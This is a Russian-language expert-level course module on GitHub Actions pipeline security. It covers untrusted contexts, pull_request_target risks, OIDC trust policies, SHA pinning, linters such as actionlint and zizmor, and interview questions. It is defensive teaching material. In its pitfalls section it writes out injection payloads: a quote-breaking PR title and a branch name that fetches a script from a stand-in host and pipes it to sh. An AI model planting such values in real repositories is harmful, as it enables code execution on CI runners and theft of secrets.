---
title: "Безопасность конвейера: экспертная теория"
lang: ru
track: cicd
kind: module
doc: expert
slug: 14-pipeline-security
part: 3
tags: [ci,security,github-actions,script-injection,oidc,pull-request-target,sha-pinning,least-privilege]
versions: "GitHub Actions, actions/checkout v7.0.1, aws-actions/configure-aws-credentials@v6, actionlint 1.7.12, act 0.2.99"
status: draft
updated: 2026-12-04
---

# Безопасность конвейера: экспертная теория

🌐 **Русский** · [English](expert.en.md)

**Уровни:** [обзор](overview.ru.md) · [1. Базовая](basics.ru.md) · [2. Продвинутая](advanced.ru.md) · **3. Экспертная** · [4. Квиз](quiz.ru.md)

Опирается на [основы](basics.ru.md) и [продвинутую теорию](advanced.ru.md).

## Справочник

### Недоверенные контексты

Документация GitHub перечисляет признак: поля, которые обычно оканчиваются на `body`, `default_branch`, `email`, `head_ref`, `label`, `message`, `name`, `page_name`, `ref`, `title`. Примеры:

| Контекст | Кто задаёт |
|---|---|
| `github.event.pull_request.title`, `.body` | автор PR |
| `github.event.issue.title`, `.body`, `github.event.comment.body` | любой, кто может открыть issue или оставить комментарий |
| `github.head_ref`, `github.event.pull_request.head.ref` | автор PR (имя ветки может содержать `$(…)`) |
| `github.event.head_commit.message`, `.author.email` | автор коммита |
| `github.event.pull_request.head.label` | автор PR |

### Триггеры и права

| Триггер | Чей workflow | Секреты | Токен |
|---|---|---|---|
| `pull_request` (форк) | из PR | нет | чтение |
| `pull_request_target` | основная ветка базового репозитория | да | базового репозитория |
| `workflow_run` | основная ветка | да | базового репозитория |
| `issue_comment` | основная ветка | да | базового репозитория |
| `push`, `workflow_dispatch` | из ветки/тега | да | по `permissions` |

### Статический анализ workflow

| Инструмент | Что находит |
|---|---|
| actionlint | синтаксис, выражения, недоверенные входы в `run`, входы actions (по встроенному списку) |
| zizmor (v1.33) | аудиты безопасности: `template-injection`, `unpinned-uses`, `excessive-permissions`, `dangerous-triggers`, `dangerous-checkout`, `artipacked`, `cache-poisoning`, `secrets-inherit` и другие |
| Dependabot | обновления actions с SHA и комментарием версии |
| CodeQL для Actions | анализ workflow как кода ([09 · Quality gates](../09-quality-gates/advanced.ru.md#sast-с-codeql)) |

zizmor устанавливается `pip install zizmor`, `pipx`, `uv tool install`, Homebrew, `cargo install --locked` или контейнером; в этом модуле он не запускался.

## Внутреннее устройство

- **Выражения.** Раннер вычисляет `${{ }}` до запуска шага и записывает готовый скрипт во временный файл; shell видит уже подставленный текст. Поэтому кавычки в шаблоне не помогают: значение само может закрыть кавычку.
- **Токен.** `GITHUB_TOKEN` — токен установки GitHub App, выпускается на job и действует, пока он идёт; его права — пересечение `permissions` и настроек.
- **OIDC.** Раннер получает от GitHub URL и токен запроса (`ACTIONS_ID_TOKEN_REQUEST_URL`, `ACTIONS_ID_TOKEN_REQUEST_TOKEN`) только при `id-token: write`; action запрашивает JWT с нужным `aud`, облако проверяет подпись по JWKS издателя.
- **Форки.** Для `pull_request` из форка GitHub выдаёт токен только на чтение и не передаёт секреты, независимо от `permissions` в workflow.

## Подвохи

### Кавычки не спасают

`run: echo '${{ github.event.pull_request.title }}'` с одинарными кавычками всё равно уязвим: заголовок `x'; id; echo '` закроет кавычку. Безопасно только `env` + `"$VAR"`.

### Имя ветки — тоже ввод

`${{ github.head_ref }}` в `run` уязвим: в имени ветки допустимы `$`, `(`, `)`, `;` и `{`. Ветка `a$(curl${IFS}evil.sh|sh)` выполнит команду.

### Линтер не видит pwn request

Workflow `pull_request_target` с checkout кода PR и секретами (пример из продвинутой теории) actionlint считает корректным:

```console
$ actionlint bad-prt.yml; echo "exit=$?"
exit=0
```

Инъекции в `run` actionlint ловит, а опасные сочетания триггеров и checkout — нет. Это задача zizmor (`dangerous-triggers`, `dangerous-checkout`) или ревью.

### checkout v7 и код из форка

`actions/checkout` v7 при `pull_request_target` и `workflow_run` по умолчанию отказывается выгружать код PR из форка; то же поведение перенесено в v6.1.0, v5.1.0, v4.4.0, v3.7.0 и v2.8.0. Обход — `allow-unsafe-pr-checkout: true`; если он нужен, это сигнал пересмотреть схему.

### Политика pull_request_target по умолчанию

GitHub ввёл политику событий по умолчанию, которая блокирует `pull_request_target` в публичных репозиториях; на частные и внутренние она не действует.

> ⚠️ Проверить: на момент написания документация описывает политику в режиме evaluate с переходом к принудительному применению 2 декабря 2026 года; фактический статус для вашего репозитория — в его настройках Actions.

### Тег reusable workflow тоже изменяем

`uses: org/ci/.github/workflows/test.yml@v1` — изменяемая ссылка, как и у actions. Политика «pinned SHA» для reusable workflows разрешает теги, поэтому их закрепление — ваша ответственность.

### OIDC без окружения

Если job выкладки не указывает `environment`, `sub` будет `…:ref:refs/heads/main`, и любой workflow из `main` (включая изменённый в PR после слияния) получит роль. Привязка к окружению добавляет ручное одобрение.

## Компромиссы и альтернативы

- **SHA-пины** — защита от подмены, но больше шума в PR обновлений; альтернатива — свой форк или зеркало actions.
- **OIDC** — нет долгоживущих ключей; нужна настройка доверия в каждом облаке.
- **Self-hosted раннеры** для публичных репозиториев опасны: код PR выполняется на вашей машине ([16 · Self-hosted раннеры](../16-self-hosted-runners/basics.ru.md)).
- **Harden-Runner** и подобные агенты — контроль исходящего трафика из job; ещё один слой, а не замена перечисленному.

## Вопросы с собеседований

<details><summary>1. Что такое script injection в GitHub Actions?</summary>

Выражение `${{ … }}` подставляется в текст скрипта до запуска shell. Если значение контролирует атакующий (заголовок PR, имя ветки, текст комментария), его кавычки и команды становятся частью скрипта.

→ [basics](basics.ru.md#инъекция-в-run)

</details>

<details><summary>2. Как безопасно использовать заголовок PR в `run`?</summary>

Передать через `env:` и обращаться как к переменной shell (`"$TITLE"`); тогда значение — данные, а не код.

→ [basics](basics.ru.md#инъекция-в-run)

</details>

<details><summary>3. Какие поля контекста недоверенные?</summary>

Всё, что задаёт автор события: поля, оканчивающиеся на `body`, `title`, `message`, `name`, `email`, `head_ref`, `label`, `ref`, `default_branch`, `page_name`.

→ [expert](expert.ru.md#недоверенные-контексты)

</details>

<details><summary>4. Зачем закреплять actions по SHA?</summary>

Тег можно переместить на другой коммит (взлом или ошибка автора); полный SHA неизменяем. Комментарий с версией и Dependabot сохраняют читаемость и обновления.

→ [basics](basics.ru.md#закрепление-actions-по-sha)

</details>

<details><summary>5. Что даёт `permissions: {}` на уровне workflow?</summary>

Отнимает у `GITHUB_TOKEN` все права; каждый job затем явно получает только нужные. Утечка токена из job без прав почти ничего не даёт.

→ [basics](basics.ru.md#минимальные-права)

</details>

<details><summary>6. Получает ли PR из форка секреты?</summary>

Для `pull_request` из форка — нет: `GITHUB_TOKEN` только на чтение, остальные секреты не передаются. Для `pull_request_target` — да, поэтому он опасен.

→ [basics](basics.ru.md#секреты-и-форки)

</details>

<details><summary>7. Чем опасен `pull_request_target`?</summary>

Он запускается в контексте базового репозитория: с секретами и токеном на запись. Если при этом собрать или запустить код из PR, атакующий получает эти права (pwn request).

→ [advanced](advanced.ru.md#pull_request_target)

</details>

<details><summary>8. Как работает OIDC с облаком?</summary>

Job с `id-token: write` получает JWT от `token.actions.githubusercontent.com`; облако проверяет подпись, `aud` и `sub` по доверительной политике и выдаёт короткоживущие учётные данные. Долгоживущих ключей в секретах нет.

→ [advanced](advanced.ru.md#oidc-вместо-ключей)

</details>

<details><summary>9. Почему `sub` в доверительной политике должен быть точным?</summary>

Шаблон `repo:acme/*` пускает любой репозиторий организации, а `repo:acme*` — и чужой репозиторий `acme-evil`. Лучше привязка к окружению: `repo:acme/shop:environment:production`.

→ [advanced](advanced.ru.md#доверительная-политика)

</details>

<details><summary>10. Что изменилось в `actions/checkout` v7 для `pull_request_target`?</summary>

По умолчанию отказывается выгружать код PR из форка при `pull_request_target` и `workflow_run`; обойти можно только явным `allow-unsafe-pr-checkout: true`. Изменение перенесено и в старые мажорные версии.

→ [expert](expert.ru.md#checkout-v7-и-код-из-форка)

</details>

<details><summary>11. Зачем `persist-credentials: false`?</summary>

По умолчанию checkout сохраняет токен для последующих git-команд; если job не делает push, токен лишний и может утечь (например, в артефакт).

→ [advanced](advanced.ru.md#persist-credentials)

</details>

<details><summary>12. Ловит ли actionlint опасный `pull_request_target`?</summary>

Нет: инъекции в `run` он находит, а связку `pull_request_target` + checkout кода PR пропускает. Для этого есть специализированные анализаторы, например zizmor (`dangerous-triggers`, `dangerous-checkout`).

→ [expert](expert.ru.md#линтер-не-видит-pwn-request)

</details>


## Связанные материалы

- [Продвинутая теория](advanced.ru.md)
- [06 · Секреты и окружения](../06-secrets-and-environments/expert.ru.md)
- [Docker: углублённая безопасность](../../../docker/modules/13-security-deep-dive/overview.ru.md)

## Источники

- [GitHub Docs: Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: OIDC reference](https://docs.github.com/en/actions/reference/security/oidc)
- [GitHub Docs: Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)
- [actions/checkout releases](https://github.com/actions/checkout/releases)
- [zizmor: Audit rules](https://docs.zizmor.sh/audits/)
